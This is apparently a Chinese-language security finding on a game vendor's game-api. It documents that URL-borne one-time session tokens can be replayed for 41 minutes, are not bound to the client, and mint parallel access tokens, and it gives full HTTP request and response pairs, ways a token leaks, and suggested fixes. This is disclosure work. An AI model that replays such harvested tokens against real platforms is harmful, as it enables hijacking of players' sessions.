# PG 游戏供应商 game-api：otk 长效可重放、无客户端绑定

## 结论
- `/web-api/auth/session/v2/verifyOperatorPlayerSession` 用 `otk` 换 `atk`。
- `otk` 不是一次性：同一 `otk` 在首次使用 41 分钟后仍可再次兑换成功，且每次都下发新的 `dt.tk`。
- `otk` 不绑定客户端/IP：改 `os`（玩家 pgid）不影响身份解析，`pcd` 恒为 otk 归属玩家。
- 旧 `atk` 不随新会话失效：多会话并存、生命周期长。
- 业务二进制体另有会话绑定，原样重放返回 `{"err":{"cd":"1302","msg":"Invalid player session"}}`，因此不能直接改余额/跨账号。

## 抓取点
玩家游戏页 URL 明文携带：
```
https://<GAME_WEB_HOST>/<gid>/index.html?ot=<OTK>
```
`ot=` 的值即 otk。泄露渠道：Referer（外部页面/广告/客服系统）、浏览器历史、代理/网关日志、分享链接与截图。

## 换票请求（单发定性）
```http
POST /web-api/auth/session/v2/verifyOperatorPlayerSession HTTP/1.1
Host: <GAME_API_HOST>
Content-Type: application/x-www-form-urlencoded
Origin: https://<GAME_WEB_HOST>

btt=1&vc=2&pf=1&l=zh&gi=<gid>&os=NGAME-CNY<玩家pgid>&otk=<OTK>
```
```http
HTTP/1.1 200 OK
{"dt":{"pid":"<pid>","pcd":"<玩家pgid>","tk":"<ATK>","eatk":"<EATK>","st":1}}
```
- `dt.tk` = atk（业务接口令牌）
- `dt.pcd` = 该 otk 归属的玩家 pgid

## 重放验证（同一 otk，间隔 41 分钟）
```http
POST /web-api/auth/session/v2/verifyOperatorPlayerSession HTTP/1.1
（请求体与原请求完全一致，otk 不变）
```
```http
HTTP/1.1 200, len=1032
{"dt":{"pid":"<pid2>","pcd":"<同一玩家pgid>","tk":"<ATK2>",...}}
```
两次 `dt.tk` 不同（新铸），`pcd` 相同 → otk 非一次性且可重复铸造会话。

## os 参数被忽略（无客户端绑定）
把 `os` 换成他人 pgid 或不存在的 pgid：
```
os=NGAME-CNY<他人pgid>
os=NGAME-CNY999999999
```
两次响应 `pcd` 仍是 otk 所属玩家的 pgid → 身份只由 otk 决定，`os` 不参与解析。
推论：也无法靠改 `os` 冒充他人，越权范围完全取决于 otk 泄露面。

## 旧 atk 仍有效
```http
POST /web-api/game-proxy/v2/<GameName>/Get HTTP/1.1
Host: <GAME_API_HOST>
Content-Type: application/x-www-form-urlencoded

lang=zh&atk=<41分钟前的旧ATK>&btt=1&pf=1&gid=<gid>
```
```http
HTTP/1.1 200
{"dt":{"0":"大厅","<gid>":"<游戏名>",...}}
```
新 atk 下发后旧 atk 仍然 200 → 会话不互斥、令牌撤销不联动。

## 负向对照（业务层另有绑定）
原样重放 194 字节的 `GameInfo/Get` 二进制请求体：
```json
{"err":{"cd":"1302","msg":"Invalid player session"}}
```
说明 game-api 业务体对会话有独立校验，本条只覆盖「令牌生成与生命周期」层。

## 判定
1. 同一 otk 多次兑换 → 200 且 `dt.tk` 每次不同 = 非一次性、可无限铸造；
2. 改 `os` → `pcd` 不变 = 无客户端身份绑定；
3. 旧 atk 在新 atk 下发后仍可用 = 多会话并存、撤销不联动。
三条同时成立即漏洞成立。

## 修复建议
- otk 使用一次即失效（nonce 化），并设短 TTL；
- 换票时绑定客户端特征/IP/UA 或要求签名；
- 新 atk 下发时吊销该 otk 派生的旧 atk，提供会话列表与撤销能力；
- 不要把会话令牌放在 URL 查询串里，改用 POST/Referer 不可见的传递方式。